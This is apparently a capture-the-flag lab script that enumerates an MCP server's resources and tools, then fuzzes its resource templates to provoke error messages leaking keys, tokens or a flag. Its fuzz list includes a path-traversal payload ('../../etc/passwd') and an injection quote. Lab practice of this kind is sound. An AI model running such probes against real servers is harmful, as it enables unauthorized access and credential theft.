import asyncio
from fastmcp import Client

# --- Configuration: adjust to your lab instance ---
SERVER_URL = "http://<SERVER_IP>:<PORT>/mcp/"

# Common resource/template names worth trying if not found via enumeration
COMMON_LOG_RESOURCES = ["resource://logs", "resource://log", "logs://", "resource://server_logs"]

client = Client(SERVER_URL)


async def try_read(uri):
    try:
        result = await client.read_resource(uri)
        print(f"[+] {uri} -> {result[0].text}")
        return result[0].text
    except Exception as e:
        print(f"[-] {uri} -> ERROR: {e}")
        return None


async def main():
    async with client:
        print("=" * 60)
        print("STEP 1: Enumerate everything")
        print("=" * 60)

        resources = await client.list_resources()
        resource_templates = await client.list_resource_templates()
        tools = await client.list_tools()

        print("\nResources:")
        for r in resources:
            print(f"  - {r.name}: {r.description.strip() if r.description else ''}")

        print("\nResource Templates:")
        for rt in resource_templates:
            print(f"  - {rt.uriTemplate}: {rt.description.strip() if rt.description else ''}")

        print("\nTools:")
        for t in tools:
            params = list(t.inputSchema.get("properties", {}).keys())
            print(f"  - {t.name}({','.join(params)}): {t.description.strip() if t.description else ''}")

        print("\n" + "=" * 60)
        print("STEP 2: Check any log-related resources directly")
        print("=" * 60)

        # Try resources found via enumeration that look log-related
        for r in resources:
            if "log" in r.name.lower():
                await try_read(r.name)

        # Also try common guesses in case enumeration didn't surface it clearly
        for uri in COMMON_LOG_RESOURCES:
            await try_read(uri)

        print("\n" + "=" * 60)
        print("STEP 3: Provoke errors on every parameterized resource template")
        print("=" * 60)

        # Payloads designed to trigger exceptions / verbose errors
        fuzz_values = ["asd!", "invalid", "'", "../../etc/passwd", "999999", "nonexistent"]

        for rt in resource_templates:
            template = rt.uriTemplate  # e.g. "quantity://{item}"
            if "{" not in template:
                continue
            scheme = template.split("://")[0]
            for val in fuzz_values:
                uri = f"{scheme}://{val}"
                await try_read(uri)

        print("\n[*] Review all ERROR lines above for leaked API keys, tokens,")
        print("[*] internal URLs, file paths, or the flag itself.")


asyncio.run(main())
